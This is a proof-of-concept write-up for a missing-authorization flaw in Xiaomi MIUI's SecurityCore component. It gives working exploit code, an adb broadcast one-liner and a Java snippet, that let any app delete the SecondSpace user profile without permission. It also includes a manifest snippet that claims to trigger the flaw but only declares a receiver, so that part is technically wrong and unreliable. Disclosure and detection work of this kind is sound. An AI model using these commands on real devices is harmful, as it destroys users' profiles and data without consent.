# PoC CR01: SecurityCore -- Remove Current User (No Authorization)

| Property | Value |
|---|---|
| Severity | CRITICAL |
| CWE | CWE-862: Missing Authorization |
| Package | `com.miui.securitycore` |
| Component | `SecondSpaceService` (dynamic broadcast receiver) |
| Action | `com.miui.securitycore.ACTION_TO_REMOVE_USER` |
| Permissions | None required |
| Verified | July 21, 2026 on Redmi Note 11 (spesn), Android 11, MIUI 13.0.7 |

## Description

The Security Core Component (`com.miui.securitycore`) contains an exposed dynamically registered broadcast
receiver in `com/miui/securityspace/service/SecondSpaceService.java`. When it receives a broadcast with
the `com.miui.securitycore.ACTION_TO_REMOVE_USER` action, it stops the current SecondSpace user, deletes it,
and then locks the screen. No permission check or caller verification is performed.

## Impact

A malicious app installed on the same device can delete a user profile (SecondSpace) without any user
interaction or permission.

## PoC: ADB One-Liner

```bash
adb shell am broadcast -a com.miui.securitycore.ACTION_TO_REMOVE_USER
```

## PoC: Java (Standalone Malicious App)

```java
// In any Activity, call:
Intent i = new Intent("com.miui.securitycore.ACTION_TO_REMOVE_USER");
sendBroadcast(i);
// The current SecondSpace user (if any) will be removed.
```

## PoC: AndroidManifest.xml Snippet

```xml
<!-- Broadcast receiver to trigger the vulnerability -->
<!-- No special permissions needed -->
<receiver android:name=".RemoveUserReceiver" android:exported="true">
    <intent-filter>
        <action android:name="com.miui.securitycore.ACTION_TO_REMOVE_USER"/>
    </intent-filter>
</receiver>
```

## Detection (Verify on Device)

```bash
# Check if SecurityCore is installed
adb shell pm list packages | grep com.miui.securitycore

# Check if the vulnerable service/permission exists
adb shell dumpsys package com.miui.securitycore | grep -i "SecondSpace\|DELETE_SECONDSPACE"
```

## Affected Versions

| Android | MIUI | Status |
|---|---|---|
| 11 | 12.5, 13.0 | VULNERABLE (tested) |
| 12 | 13.x | LIKELY VULNERABLE |
| 13 | 14.x | MAY BE PATCHED |
| 14+ | HyperOS 1.x | LIKELY PATCHED |

## Reference

Oversecured -- 20 Security Issues Found in Xiaomi Devices
https://oversecured.com/blog/20-security-issues-found-in-xiaomi-devices
